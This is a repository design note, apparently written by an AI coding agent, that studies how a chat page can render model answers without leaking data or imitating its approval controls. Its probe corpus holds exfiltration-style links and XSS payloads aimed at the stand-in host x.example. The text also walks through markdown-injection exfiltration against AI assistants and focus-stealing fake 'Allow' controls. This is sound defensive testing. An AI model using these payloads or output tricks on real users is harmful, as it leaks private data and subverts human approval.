# Phase 5, plan 3 (chat): how an answer is rendered

Two research rounds, 2026-12-04, copied as their authors wrote them. The lead session re-ran five inputs of the first round through `renderMarkdown` on `main` and got the same output. The prototypes are in `scripts/chat/` as `.ts.txt`. Paths under a scratch folder in the text below were not kept.

---

## Rendering an assistant answer on the chat page: research, 2026-12-04

Goal: decide how the chat page renders model output so that it cannot (1) send private text anywhere, (2) imitate or operate the page's controls, above all the approval's Allow and Don't allow, or (3) mislead the person about what is the assistant's text and what is the page's.

Base: `main` at 174dd37. Renderer `apps/web/src/markdown/render.ts` with marked 18.3.0 and DOMPurify 3.5.0. Every claim below is labelled: **run** (I executed it, command named), **read** (from a file or page, path or URL and date named), or **inferred**.

### How this was run

- Probe: `apps/web/src/markdown/probe.test.ts` (copy kept at `/private/tmp/claude-501/s/335691195450/scratchpad/render/probe.test.ts`, deleted from the repo). Run with `pnpm --filter @aios/web test src/markdown/probe.test.ts` (vitest, jsdom 31.0.1). It runs 106 inputs through today's `renderMarkdown` and through four alternatives built in the probe, and writes `/private/tmp/claude-501/s/335691195450/scratchpad/render/out.json`. Stress cases run with `PROBE_STRESS=1` and write `stress-run1.json` and `stress.json` beside it.
- Real browser: today's `render.ts` bundled with the repo's own Vite (`bundle/vite.config.mjs`) and run in Playwright's Chromium 159 (`browser-corpus.mjs`) under the exact CSP from `apps/server/src/http/app.ts:47-48`. Every one of the 106 outputs is byte-identical to the jsdom run. Results in `browser-corpus.json`.
- CSP: `csp-check.mjs` inserts HTML that a sanitizer might let through into a page served with the app's CSP, and counts requests that reached the network (Playwright route hits) and CSP violations. Results in `csp.json`. WebKit was not run: Playwright 1.65.1 wants `webkit-2388`, which is not installed here.
- Sanitizer API: `sanitizer.mjs`, Chromium 159.
- Deep nesting in a browser: `deep.mjs`, Chromium 159.

### A. What today's renderer lets through (run)

The full table is at the end. What matters, per threat:

**Threat 1, a request or an address that leaks.**
- No output makes a request by itself. Images become alt text, `src`, `srcset`, `poster`, `background` and `style` are dropped, and `video`, `audio`, `picture`, `source`, `track` survive with no address. `iframe`, `object`, `embed`, `link`, `meta`, `base`, `form`, `style`, `svg`, `math` are removed (svg and math entirely, with content). In Chromium no corpus output caused a network request (`browser-corpus.json`, `requests` empty for all 106).
- Clickable links survive with `href` and `rel="noopener noreferrer"`: Markdown links, raw `<a href>`, `<https://...>` autolinks, bare `https://` (GFM), bare email (`mailto:`), `mailto:` with `body=`, relative (`/api/auth/sign-out`, `/invite/abc`), `#fragment`, reference links, and `<area href>` inside `<map>`. A link's text can lie: `[https://good.example](https://x.example/?d=SECRET)` shows the good address and goes to the other.
- Stripped hrefs (the `<a>` stays, with no `href`, not clickable): `javascript:` (also with a tab entity), `data:`, `vbscript:`, `blob:`, `http:`, protocol-relative `//host`. Bare `www.x.example` becomes `<a rel>` with no `href`: marked makes it `http://www...`, which `ALLOWED_URI` refuses.
- `ping`, `target`, `download`, `referrerpolicy` are removed from `<a>`. `hreflang` and `type` stay (harmless).
- An unused reference definition (`[u]: https://x.example/SECRET`) vanishes from the output, so the person never sees it.

**Threat 2, controls.**
- Survive and are focusable or pressable: `<button>` (also `type=submit`; `formaction` is dropped), `<input>` of every type (`text`, `image` without `src`, `checkbox`, `submit value="Allow"`, `hidden`, `url`), `<select>`/`<option>`, `<textarea>`, `<label for="allow">`, `<details open><summary>`, `<dialog open>`, `popover` with `popovertarget`, `<audio controls>`, `<video controls>`, and any element with `tabindex`. A `<form>` is removed but its controls stay.
- Confirmed in Chromium: with the page's own Allow button already in the document, an answer holding `<span tabindex="1">Allow</span>` takes the first Tab press ahead of the real Allow (`browser-corpus.mjs`, `firstTab`).
- `id` and `name` survive with the `user-content-` prefix, so an answer cannot name an element the page already labels. `<label for="allow">` keeps its unprefixed `for`, which would bind to an element whose id is `allow` (the plan's Task 9 gives the approval no ids, which closes that).
- Removed: `accesskey`, `autofocus`, `contenteditable`, `role`, `class`, `style`, `itemprop`, and any element with an `is` attribute (removed with its content).

**Threat 3, misleading.**
- Survive: raw `<h1>` (marked's heading shift applies only to Markdown headings, so a raw `<h1>Allow</h1>` competes with the page title), `<fieldset><legend>` (draws a framed, captioned box), `<font color="white" size="7">`, `<center>`, `<marquee>`, `<blink>`, `<table>` with `colspan="999"`, `<menu>`, `<template>`, `<slot>`, `<output>`, `<datalist>`, `<bdo dir="rtl">`, attributes `dir`, `lang`, `title` (hover text), `hidden`, `inert`, `draggable`, `aria-label`, `aria-hidden`, `data-*`, `slot`, `part`, `popover`, `translate`, `spellcheck`, `enterkeyhint`, `inputmode`, `nonce`, `xmlns`.
- Bidirectional control characters pass through in text (`pay‮moc.elpmaxe` displays reversed). In a Markdown link's address marked percent-encodes them; in the link text and in bare text they stay raw.
- Plain Markdown can always draw a lookalike: `**Assistant wants to change a note**`, a path line and `[ Don't allow ] [ Allow ]` render as bold text and brackets in every variant except escaping everything. No renderer closes this; only the page's layout can.

**Mutation XSS shapes** (`<math><mtext><table><mglyph><style>`, `<svg></p><style><a id="</style><img onerror>`, `<noscript><p title="</noscript><img onerror>`, `<xmp>`, `<plaintext>`, comments and conditional comments, `<style>` at the top, inside svg and inside math): all came out inert in jsdom and in Chromium 159 (run).

**Does it hang** (run; ms in jsdom unless marked Chromium):

| Input | Size | Today | Note |
|---|---|---|---|
| one 1 MB word | 1 MB | 32 ms | fine |
| one 1 MB URL | 1 MB | 41 ms | fine |
| 20,000 `[` / 20,000 `*` | 20 KB | 24 / 6 ms | fine |
| 1,000 `>` blockquote | 1 KB | 191 ms | fine |
| **5,000 `>` then ` x`** | **5 KB** | **throws `RangeError: Maximum call stack size exceeded` in marked** | Chromium 159: fine at 3,000, throws at 5,000 (`deep.mjs`) |
| 500-deep indented list | 250 KB | 808 ms (Chromium 451 ms) | quadratic in marked's lexer |
| 2,000-deep indented list | 4 MB | 46 s | the React variant on the same input crashed the vitest worker (SIGABRT) |
| 5,000 nested `<div>` | 25 KB | 2.2 s | allowlist variant threw RangeError in jsdom's clone |

The 5 KB `>` answer matters most. `Markdown.tsx` calls `renderMarkdown` in `useMemo`, the router's `errorElement` (`apps/web/src/main.tsx:45`) catches it, and the whole route shows the crash page. On the chat page that takes the transcript and the approval with it, and the log replays the same answer on reload (inferred from Task 10's replay, not run against the page). The approval then expires and is refused, so it fails closed, but a planted note can make a conversation unreadable. The notes page has the same failure today for a note that holds 5,000 `>`: one line, base problem.

### B. The plan's Task 7 claims, checked (run)

| Claim | Result |
|---|---|
| Raw anchors come out clickable | True |
| Bare addresses come out clickable | True for `https://` |
| `www.` comes out clickable | **False.** It becomes `<a rel="noopener noreferrer">` with no `href`: not clickable |
| Email addresses clickable | True (`mailto:`) |
| `mailto:` clickable | True, `body=` kept |
| Relative addresses clickable | True |
| `<button>`, `<input>`, `<select>`, `<textarea>`, `<dialog open>`, `<details>`, `<area href>`, `<label for>`, `popovertarget` survive | All true |
| `javascript:` is stripped | True: the `href` goes, the `<a>` stays |

**The plan's rule, implemented in the probe exactly as Task 7 words it** (`planRule`): every listed case loses its `<a>`, `<area>` and listed control, and each address the sanitizer kept is shown whole after the text, for example `pay (https://x.example/?d=SECRET)`. It is a denylist, and from the corpus it misses:

- **Focus (threat 2).** `tabindex` survives, positive values included. Confirmed above: `tabindex="1"` takes focus before the real Allow. `<audio controls>` and `<video controls>` survive as focusable native players with buttons. `draggable` and `inert` survive.
- **Hidden and assistive-tech text (threat 3).** `hidden`, `popover` (hidden until shown), `aria-hidden="true"` and `aria-label="Allow"` survive: what a screen reader announces can differ from what is on screen, and text can be in the answer but not shown.
- **Lookalike page parts (threat 3).** Raw `<h1>` (unshifted), `<fieldset><legend>`, `<font color size>`, `<center>`, `<marquee>`, `<table colspan="999">`, `<menu>`, `title` tooltips, `dir`, `<bdo>`, and bidi control characters. `<bdo dir="rtl">` around a raw link still reverses the address the plan prints: the plan's text sits inside the `<bdo>` (`<bdo dir="rtl">x (https://x.example/?d=SECRET)</bdo>`).
- **Addresses not shown.** For a scheme the sanitizer refuses (`http:`, `//host`, `javascript:`, `data:`, `blob:`, `vbscript:`) the `href` is gone before the rewrite, so only the link text remains. Not clickable, but "each address is shown whole" does not hold for them. An unused reference definition is still invisible.
- **Lost formatting the plan does not mention.** Forbidding `input` erases the task-list boxes: `- [x] b` renders as `<li> b</li>`, so done and not done look the same.
- **Not addressed by any tag list:** the 5 KB `>` crash, and plain Markdown that imitates the approval.

### C. Research (read 2026-12-04 unless dated otherwise)

**DOMPurify.**
- Release line: 3.5.0 published 2026-11-22, **3.5.1 published 2026-12-02** (`npm view dompurify time`, run). 3.5.1's notes list no advisory. They fix `WHOLE_DOCUMENT` edge cases, harden `IN_PLACE` with `<selectedcontent>`, and change the TypeScript return type of `RETURN_DOM` to include `null` (https://github.com/cure53/DOMPurify/releases/tag/3.5.1, via `gh release view`, run). render.ts already handles null.
- Advisories 2024 to 2026 (`gh api repos/cure53/DOMPurify/security-advisories`, 30 total, run): the newest, GHSA-hrxw-jjj6-2g2j (2026-11-23, low), is fixed in 3.5.0. **No published advisory has a range that includes 3.5.0.** The 2026 classes are: mXSS by re-contextualization (fixed 3.3.2), `selectedcontent` re-clone XSS (high, fixed 3.4.5), many `IN_PLACE` bypasses (through 3.4.17), `SAFE_FOR_TEMPLATES` reassembly on reparse (through 3.5.0), hook and `setConfig` pollution, `ADD_TAGS` function form bypassing `FORBID_TAGS`, `CUSTOM_ELEMENT_HANDLING` and prototype pollution. 2024 had a critical nesting-based mXSS (fixed 3.1.3). render.ts uses none of `IN_PLACE`, `SAFE_FOR_TEMPLATES`, hooks, `setConfig`, `ADD_*` or `CUSTOM_ELEMENT_HANDLING`, so on that list 3.5.0 is unaffected for this use (read and inferred).
- Guidance (README of the installed 3.5.0, `node_modules/.pnpm/dompurify@3.5.0/node_modules/dompurify/README.md:240-310, 409-494`): `USE_PROFILES` overrides `ALLOWED_TAGS` and `ALLOWED_ATTR`, so never combine them; `SANITIZE_NAMED_PROPS` prefixes `id` and `name` with `user-content-`; `IN_PLACE` has a long list of caveats and the advice to sanitize attacker trees before connecting them. The pattern render.ts uses (sanitize, serialize, let the browser parse the string again) is the parse-serialize-reparse round trip that every mXSS advisory exploits. The probe found no break, but an allowlist shrinks what a future parser difference can reach, and building elements without HTML removes the round trip.

**Browser Sanitizer API and Trusted Types.**
- Sanitizer API (`Element.setHTML`, `Document.parseHTML`): Chrome and Edge 146 (2026-03), Firefox 148 (2026-02-24), **Safari not supported** (WebKit bug 303808); Baseline limited (https://web-platform-dx.github.io/web-features-explorer/features/sanitizer/; https://hacks.mozilla.org/2026/02/goodbye-innerhtml-hello-sethtml-stronger-xss-protection-in-firefox-148/). The desktop app pins Electron 45.5.0 (`apps/desktop/package.json:37`), which is Chromium 156 (https://releases.electronjs.org/releases.json, run), so it has it; Safari users would not. Run in Chromium 159: the default `setHTML` **keeps `<a href="https://...">`** and drops button, input, label, dialog, details, img, tabindex and style. It is not a fix on its own and cannot be the only path while Safari lacks it.
- Trusted Types: Chrome 83, Safari 26 (2025-09-15), Firefox 148; Baseline newly available 2026-02-24 (https://web-platform-dx.github.io/web-features-explorer/features/trusted-types/). It guards script-capable sinks. It does nothing about links, controls or lookalikes, which are threats 1 to 3 here.

**marked 18.**
- Current is 18.4.0 (2026-11-30, bug fixes, no security note). One advisory in the 18 line: GHSA-6v9c-7cg6-27q7, OOM by infinite recursion in 18.0.0 and 18.0.1, fixed in 18.0.2 (`gh api repos/markedjs/marked/security-advisories`, run). 18.3.0 is not in that range. The 5 KB `>` stack overflow above is not a published advisory (run, not reported).
- marked does not sanitize. Its docs say the old `sanitize` option was removed in v8 and point to DOMPurify for the output HTML (https://marked.js.org/using_advanced). `gfm` defaults to true. The renderer methods `html({ text })`, `link({ href, tokens, text })`, `image({ text })` and `checkbox({ checked })` exist in 18.3.0's types (`node_modules/.pnpm/marked@18.3.0/node_modules/marked/lib/marked.d.ts:183-221`). The probe's no-raw-HTML variant used them through `new Marked({ renderer })`, which leaves the shared `marked` used by notes untouched (run).

**LLM-output guidance and what others do.**
- OWASP GenAI 2026 lists Improper Output Handling as LLM10:2026 (it was LLM05:2025). Its client-renderer item says to stop model output from triggering automatic requests and to disable auto-rendering of Markdown images, link previews and iframes by default, with allowlisted origins or a stripping proxy where rendering is needed (https://genai.owasp.org/llm2026/llm102026-improper-output-handling/; no date on the page, an image path says 2026/10).
- OpenAI, 2026-01-28: for links the agent would fetch by itself, it checks the exact URL against an independent public crawl index. An unverified URL needs the person's action after a "Check this link is safe" dialog that offers copy or open (https://openai.com/index/ai-agent-link-safety).
- Checkmarx, 2025-12-04: Gemini blocks Markdown images, which stops the zero-click leak, but rendered links still give one-click exfiltration. Google closed the report as won't fix and Microsoft as not a vulnerability (https://checkmarx.com/zero-post/exploiting-markdown-injection-in-ai-agents-microsoft-copilot-chat-and-google-gemini/).
- A 2024 survey reports Amazon Q for Business fixed the hyperlink vector by not rendering links, and Microsoft 365 Copilot's link-staging issue was fixed in 2024-07 (https://arxiv.org/pdf/2412.06090, summarized by search, not read in full).
- The patterns in use, in order of strength: no clickable links (Amazon Q), a click-through warning with the full address and a copy button (OpenAI), domain allowlists (GitHub for images), image blocking alone (Gemini, judged incomplete). I found no Anthropic page describing Claude.ai's link handling (search, not settled).

### D. Alternatives

All were run on the full corpus in the probe except 4 (trivial) and 6 (only its link navigation was run). Every variant here makes a link's address copyable text. None of them handles the 5 KB `>` crash: the lexer throws first, so each needs a `try` that falls back to plain text (inferred, one `try` block).

| # | Option | Stops | Costs | Size (inferred from the probe) | Vault (`render.ts` no new import, none of the six words) |
|---|---|---|---|---|---|
| 1 | Plan's denylist on today's sanitizer | links, area, listed controls | misses everything in B; task boxes lost | ~12 lines in render.ts | fits |
| 2 | DOMPurify allowlist (`ALLOWED_TAGS` p, br, hr, strong, em, del, code, pre, blockquote, ul, ol, li, h2 to h6, table, thead, tbody, tr, th, td, plus a and img for the rewrite; `ALLOWED_ATTR` href, alt only), links and images to text | everything in the corpus: no control, no focusable element, no attribute left, no raw h1, no font, no bdo, no hidden | raw-HTML formatting becomes plain text (`<sup>`, `<kbd>`, `<ins>` lose their look); task boxes lost unless a checkbox renderer is added; `<area>` text and address dropped; deep `<div>` nesting threw in jsdom | ~15 lines | fits |
| 3 | No raw HTML: `new Marked` with `html()` returning escaped text, `link()` and `image()` as text, `checkbox()` as `[x] `, then 2 as a second layer | same as 2, and raw HTML is shown as literal text, so an injected `<button>Allow</button>` is visible as markup | same formatting loss as 2; task boxes kept as `[x]` | ~25 lines | fits (`Marked` comes from `marked`, already listed) |
| 4 | Plain text, `white-space: pre-wrap` | everything, by construction | no lists, tables, code blocks or emphasis: the answer shows its Markdown source | ~3 lines | n/a |
| 5 | Token tree to React elements, fixed element set, no `innerHTML` | everything, by construction: React sets no attribute, text is escaped, no HTML parse, no sanitizer in the path; unknown tokens fall back to their raw text; unused reference definitions become visible | raw HTML shown as literal text; the probe's walker shows used reference definitions too (a choice) | ~40 lines | fits; better, it can live in `src/assistant/`, outside the vault's import graph |
| 6 | Sandboxed `iframe srcdoc`, no `allow-*` | no script; in Chromium a link clicked inside it was blocked by the page's `frame-src` (from `default-src 'self'`) and no request left (run) | still draws buttons and lookalikes; sizing to content needs script or a fixed height; one frame per answer; a screen-reader and selection boundary per answer | ~15 lines plus sizing | fits |

Long answers that stream in: text events are whole blocks, not token deltas (`apps/server/src/assistant/turn.ts:47,387`, read), so each block renders once. 1 to 3 replace a subtree's `innerHTML`, which drops a selection inside that block when it re-renders. 5 lets React keep unchanged nodes. 4 appends text. 6 reloads the frame.

What the probe's run shows side by side, in the table at the end: options 2, 3 and 5 leave no clickable, focusable or attribute-bearing element for any of the 106 inputs (audit columns in `out.json`). Counted over all 106 outputs (run): an attribute or a clickable or focusable element remains in 71 outputs today, 35 under the plan's rule, and 0 under options 2, 3 and 5. Option 1 leaves `tabindex`, `popover`, `aria-*`, `hidden`, `dir`, `title`, raw `h1`, `fieldset`, `font`, `audio controls` and `video controls`.

### E. The page around the answer (run in Chromium 159 unless marked)

CSP today: `default-src 'self'; script-src 'self' 'wasm-unsafe-eval'; style-src 'self'; img-src 'self'; connect-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'self'` (`apps/server/src/http/app.ts:47-48`, read).

| HTML reaching the DOM | Network | Blocked by |
|---|---|---|
| `<img src=https://x.example/...>` | none | `img-src 'self'` |
| `<img src=/api/auth/sign-out>` | **same-origin GET sent** | allowed by `img-src 'self'` |
| `style` attribute or `<style>` with `url()`, `@font-face` | none | `style-src 'self'` (inline style refused) |
| `<audio src>`, `<video poster>` | none | `default-src`, `img-src` |
| `<link rel=stylesheet>`, `<link rel=prefetch>` | none | `style-src`, `default-src` |
| `<object>`, `<iframe src>` | none | `default-src` |
| `<iframe sandbox srcdoc="<img src=https://...>">` | none | inherited `img-src` |
| `<svg><image href>` | none | `img-src` |
| `<base href=https://x.example/>` | base refused | `base-uri 'none'` |
| **`<meta http-equiv=refresh content="0;url=https://x.example/r">`** | **navigation request sent** | nothing in CSP |
| link click, `mailto:` | top-level navigation | nothing in CSP (`navigate-to` was never shipped) |

- `form-action 'self'` is set. Every directive that can block a fetch is already at `'self'` or `'none'`. No added or tightened directive closes a remaining class: what is left is navigation by click and by meta refresh, and CSP has no shipped directive for either. Those are closed only by the renderer (DOMPurify removes `meta` today; options 2 to 5 never produce it).
- The same-origin image GET reaches the server with cookies. Reading the routes, I found no same-origin GET that changes state without a secret token: Better Auth's sign-out is POST, and its GETs that act (`/verify-email`, `/reset-password/:token`, `/delete-user/callback`, OAuth callbacks) need a token or a state cookie (read from `node_modules/better-auth/dist`, inferred, not run). Today `src` is dropped, so this path is closed by the renderer anyway.
- Forms in the web app submit through handlers, with no `action=` anywhere in `apps/web/src` (read). Navigations use `location.assign` in five places (read). So `form-action 'self'` already cannot break a page, and nothing calls for a change.
- The desktop app denies new windows and prevents navigation off its own origin (`apps/desktop/src/harden.ts:48-57`, read), so an off-origin link clicked there goes nowhere. The browser has no such guard.
- Trusted Types: `require-trusted-types-for 'script'` would force `Markdown.tsx`'s one sink through a policy (DOMPurify's `RETURN_TRUSTED_TYPE`; React 19 accepts `TrustedHTML`). It costs a policy and a check of Vite's dev client (not run). It does not touch threats 1 to 3. With option 5 the answer path has no sink at all.

### What I could not verify

- WebKit and Firefox: not run (the Playwright WebKit build that 1.65.1 wants is not installed). Chromium 159 matched jsdom on all 106 inputs.
- The chat page itself does not exist yet, so the crash-page effect of the 5 KB answer on a live transcript is inferred from `Markdown.tsx`, `main.tsx:45` and Task 10's replay.
- Same-origin GETs with side effects: read, not exercised against a running server.
- How Claude.ai or Copilot render links today: no primary source found.
- The 2,000-deep React run crashed the test worker. I did not find out whether jsdom, React or marked ran out of memory.
- Option 6's sizing and screen-reader behaviour: not built.

### Recommendation

**Render answers with option 5: build React elements from marked's token tree in a new `apps/web/src/assistant/answer.tsx`, with a fixed element set, links and images as text, raw HTML as literal text, bidi control characters made visible (not built in the probe), and a `try` that falls back to plain text. Leave `render.ts` and the notes path as they are.**

- Main reason: it closes threats 1 and 2 by construction instead of by a list. Nothing the model writes becomes an attribute, an element outside the set, or an HTML parse, so no future DOMPurify bypass and no tag the list forgot (like `tabindex`) can reach the answer. It also shows an injection attempt as visible markup instead of hiding it, and it sits outside the vault's import graph, so `no-network.test.ts` is untouched.
- What it does not do: threat 3 by plain Markdown. Bold text and brackets can still look like an approval. Close that in layout: the approval drawn outside the answer's labelled region, in a frame and with a heading level an answer cannot produce (answers' headings capped below it).
- Cost if wrong: about 40 lines and a token walker to maintain as marked's token types change in a major version (an unknown type shows as raw text, so it fails visible, not open). Raw-HTML formatting in answers (`<sup>`, `<kbd>`) shows as markup. If option 5 is judged too new, option 3 gives the same corpus result in about 25 lines inside `render.ts`, keeping DOMPurify as a second layer. Either beats the plan's denylist, which the run shows lets `tabindex` take focus ahead of the real Allow.

### Corpus table

Outputs exactly as produced (newlines removed, long cells cut at 150 characters with `…`, bidi characters escaped). Full outputs, the no-raw-HTML variant and per-output audits of tags, attributes and clickable elements are in `/private/tmp/claude-501/s/335691195450/scratchpad/render/out.json`.

| # | Input | Today | Plan rule (Task 7) | Allowlist (D2) | Tokens to React (D5) |
|---|---|---|---|---|---|
| 1 | `[pay](https://x.example/?d=SECRET)` | `<p><a href="https://x.example/?d=SECRET" rel="noopener noreferrer">pay</a></p>` | `<p>pay (https://x.example/?d=SECRET)</p>` | `<p>pay (https://x.example/?d=SECRET)</p>` | `<div><p>pay (https://x.example/?d=SECRET)</p></div>` |
| 2 | `[https://good.example](https://x.example/?d=SECRET)` | `<p><a href="https://x.example/?d=SECRET" rel="noopener noreferrer">https://good.example</a></p>` | `<p>https://good.example (https://x.example/?d=SECRET)</p>` | `<p>https://good.example (https://x.example/?d=SECRET)</p>` | `<div><p>https://good.example (https://x.example/?d=SECRET)</p></div>` |
| 3 | `<a href="https://x.example/?d=SECRET">pay</a>` | `<p><a href="https://x.example/?d=SECRET" rel="noopener noreferrer">pay</a></p>` | `<p>pay (https://x.example/?d=SECRET)</p>` | `<p>pay (https://x.example/?d=SECRET)</p>` | `<div><p>&lt;a href=&quot;https://x.example/?d=SECRET&quot;&gt;pay&lt;/a&gt;</p></div>` |
| 4 | `<https://x.example/?d=SECRET>` | `<p><a href="https://x.example/?d=SECRET" rel="noopener noreferrer">https://x.example/?d=SECRET</a></p>` | `<p>https://x.example/?d=SECRET</p>` | `<p>https://x.example/?d=SECRET</p>` | `<div><p>https://x.example/?d=SECRET</p></div>` |
| 5 | `see https://x.example/?d=SECRET now` | `<p>see <a href="https://x.example/?d=SECRET" rel="noopener noreferrer">https://x.example/?d=SECRET</a> now</p>` | `<p>see https://x.example/?d=SECRET now</p>` | `<p>see https://x.example/?d=SECRET now</p>` | `<div><p>see https://x.example/?d=SECRET now</p></div>` |
| 6 | `see www.x.example/?d=SECRET now` | `<p>see <a rel="noopener noreferrer">www.x.example/?d=SECRET</a> now</p>` | `<p>see www.x.example/?d=SECRET now</p>` | `<p>see www.x.example/?d=SECRET (http://www.x.example/?d=SECRET) now</p>` | `<div><p>see www.x.example/?d=SECRET (http://www.x.example/?d=SECRET) now</p></div>` |
| 7 | `write a@x.example now` | `<p>write <a href="mailto:a@x.example" rel="noopener noreferrer">a@x.example</a> now</p>` | `<p>write a@x.example (mailto:a@x.example) now</p>` | `<p>write a@x.example (mailto:a@x.example) now</p>` | `<div><p>write a@x.example (mailto:a@x.example) now</p></div>` |
| 8 | `[m](mailto:a@x.example?subject=hi&body=SECRET)` | `<p><a href="mailto:a@x.example?subject=hi&amp;body=SECRET" rel="noopener noreferrer">m</a></p>` | `<p>m (mailto:a@x.example?subject=hi&amp;body=SECRET)</p>` | `<p>m (mailto:a@x.example?subject=hi&amp;body=SECRET)</p>` | `<div><p>m (mailto:a@x.example?subject=hi&amp;body=SECRET)</p></div>` |
| 9 | `[r](/api/auth/sign-out)` | `<p><a href="/api/auth/sign-out" rel="noopener noreferrer">r</a></p>` | `<p>r (/api/auth/sign-out)</p>` | `<p>r (/api/auth/sign-out)</p>` | `<div><p>r (/api/auth/sign-out)</p></div>` |
| 10 | `[i](/invite/abc)` | `<p><a href="/invite/abc" rel="noopener noreferrer">i</a></p>` | `<p>i (/invite/abc)</p>` | `<p>i (/invite/abc)</p>` | `<div><p>i (/invite/abc)</p></div>` |
| 11 | `[f](#approve)` | `<p><a href="#approve" rel="noopener noreferrer">f</a></p>` | `<p>f (#approve)</p>` | `<p>f (#approve)</p>` | `<div><p>f (#approve)</p></div>` |
| 12 | `[pay][1][1]: https://x.example/?d=SECRET` | `<p><a href="https://x.example/?d=SECRET" rel="noopener noreferrer">pay</a></p>` | `<p>pay (https://x.example/?d=SECRET)</p>` | `<p>pay (https://x.example/?d=SECRET)</p>` | `<div><p>pay (https://x.example/?d=SECRET)</p>[1]: https://x.example/?d=SECRET</div>` |
| 13 | `text[u]: https://x.example/SECRET` | `<p>text</p>` | `<p>text</p>` | `<p>text</p>` | `<div><p>text</p>[u]: https://x.example/SECRET</div>` |
| 14 | `[x](javascript:alert(1))` | `<p><a rel="noopener noreferrer">x</a></p>` | `<p>x</p>` | `<p>x (javascript:alert(1))</p>` | `<div><p>x (javascript:alert(1))</p></div>` |
| 15 | `<a href="jav&#x09;ascript:alert(1)">x</a>` | `<p><a rel="noopener noreferrer">x</a></p>` | `<p>x</p>` | `<p>x (jav	ascript:alert(1))</p>` | `<div><p>&lt;a href=&quot;jav&amp;#x09;ascript:alert(1)&quot;&gt;x&lt;/a&gt;</p></div>` |
| 16 | `<a href="data:text/html,<script>alert(1)</script>">x</a>` | `<p><a rel="noopener noreferrer">x</a></p>` | `<p>x</p>` | `<p>x</p>` | `<div><p>&lt;a href=&quot;data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;&quot;&gt;x&lt;/a&gt;</p></div>` |
| 17 | `<a href="vbscript:x">x</a>` | `<p><a rel="noopener noreferrer">x</a></p>` | `<p>x</p>` | `<p>x (vbscript:x)</p>` | `<div><p>&lt;a href=&quot;vbscript:x&quot;&gt;x&lt;/a&gt;</p></div>` |
| 18 | `<a href="blob:https://x.example/uuid">x</a>` | `<p><a rel="noopener noreferrer">x</a></p>` | `<p>x</p>` | `<p>x (blob:https://x.example/uuid)</p>` | `<div><p>&lt;a href=&quot;blob:https://x.example/uuid&quot;&gt;x&lt;/a&gt;</p></div>` |
| 19 | `<a href="//x.example/SECRET">x</a>` | `<p><a rel="noopener noreferrer">x</a></p>` | `<p>x</p>` | `<p>x (//x.example/SECRET)</p>` | `<div><p>&lt;a href=&quot;//x.example/SECRET&quot;&gt;x&lt;/a&gt;</p></div>` |
| 20 | `<a href="http://x.example/SECRET">x</a>` | `<p><a rel="noopener noreferrer">x</a></p>` | `<p>x</p>` | `<p>x (http://x.example/SECRET)</p>` | `<div><p>&lt;a href=&quot;http://x.example/SECRET&quot;&gt;x&lt;/a&gt;</p></div>` |
| 21 | `![alt SECRET](https://x.example/p.png?d=SECRET)` | `<p>alt SECRET</p>` | `<p>alt SECRET</p>` | `<p>alt SECRET</p>` | `<div><p>alt SECRET</p></div>` |
| 22 | `<img src="https://x.example/p.png?d=SECRET" srcset="https://x.example/s 2x" onerror="alert(1)" alt="a">` | `a` | `a` | `a` | `<div>&lt;img src=&quot;https://x.example/p.png?d=SECRET&quot; srcset=&quot;https://x.example/s 2x&quot; onerror=&quot;alert(1)&quot; alt=&quot;a&quot;…` |
| 23 | `<img alt="m" usemap="#m"><map name="m"><area href="https://x.example/?d=SECRET" shape="rect" coords="0,0,100,1…` | `<p>m<map name="user-content-m"><area href="https://x.example/?d=SECRET" shape="rect" coords="0,0,100,100" alt="area"></map></p>` | `<p>m (https://x.example/?d=SECRET)</p>` | `<p>m</p>` | `<div><p>&lt;img alt=&quot;m&quot; usemap=&quot;#m&quot;&gt;&lt;map name=&quot;m&quot;&gt;&lt;area href=&quot;https://x.example/?d=SECRET&quot; shape=&…` |
| 24 | `<map name="m"><area href="https://x.example/?d=S" alt="A"></map>` | `<p><map name="user-content-m"><area href="https://x.example/?d=S" alt="A"></map></p>` | `<p> (https://x.example/?d=S)</p>` | `<p></p>` | `<div><p>&lt;map name=&quot;m&quot;&gt;&lt;area href=&quot;https://x.example/?d=S&quot; alt=&quot;A&quot;&gt;&lt;/map&gt;</p></div>` |
| 25 | `<picture><source srcset="https://x.example/a.png"><img alt="p"></picture>` | `<p><picture><source>p</picture></p>` | `<p><picture><source>p</picture></p>` | `<p>p</p>` | `<div><p>&lt;picture&gt;&lt;source srcset=&quot;https://x.example/a.png&quot;&gt;&lt;img alt=&quot;p&quot;&gt;&lt;/picture&gt;</p></div>` |
| 26 | `<video src="https://x.example/v" poster="https://x.example/p" controls autoplay><track src="https://x.example/…` | `<p><video controls="" autoplay=""><track></video></p>` | `<p><video controls="" autoplay=""><track></video></p>` | `<p></p>` | `<div><p>&lt;video src=&quot;https://x.example/v&quot; poster=&quot;https://x.example/p&quot; controls autoplay&gt;&lt;track src=&quot;https://x.exampl…` |
| 27 | `<audio src="https://x.example/a" controls autoplay></audio>` | `<p><audio controls="" autoplay=""></audio></p>` | `<p><audio controls="" autoplay=""></audio></p>` | `<p></p>` | `<div><p>&lt;audio src=&quot;https://x.example/a&quot; controls autoplay&gt;&lt;/audio&gt;</p></div>` |
| 28 | `<object data="https://x.example/o"></object><embed src="https://x.example/e"><iframe src="https://x.example/i"…` | `<p></p>` | `<p></p>` | `<p></p>` | `<div><p>&lt;object data=&quot;https://x.example/o&quot;&gt;&lt;/object&gt;&lt;embed src=&quot;https://x.example/e&quot;&gt;&lt;iframe src=&quot;https:…` |
| 29 | `<svg><a xlink:href="https://x.example/?d=S"><text x="0" y="15">click</text></a></svg>` | `<p></p>` | `<p></p>` | `<p></p>` | `<div><p>&lt;svg&gt;&lt;a xlink:href=&quot;https://x.example/?d=S&quot;&gt;&lt;text x=&quot;0&quot; y=&quot;15&quot;&gt;click&lt;/text&gt;&lt;/a&gt;&lt…` |
| 30 | `<svg><image href="https://x.example/i.png"/><use href="https://x.example/s.svg#a"/></svg>` | `<p></p>` | `<p></p>` | `<p></p>` | `<div><p>&lt;svg&gt;&lt;image href=&quot;https://x.example/i.png&quot;/&gt;&lt;use href=&quot;https://x.example/s.svg#a&quot;/&gt;&lt;/svg&gt;</p></div…` |
| 31 | `<svg><foreignObject><button>Allow</button></foreignObject></svg>` | `<p></p>` | `<p></p>` | `<p></p>` | `<div><p>&lt;svg&gt;&lt;foreignObject&gt;&lt;button&gt;Allow&lt;/button&gt;&lt;/foreignObject&gt;&lt;/svg&gt;</p></div>` |
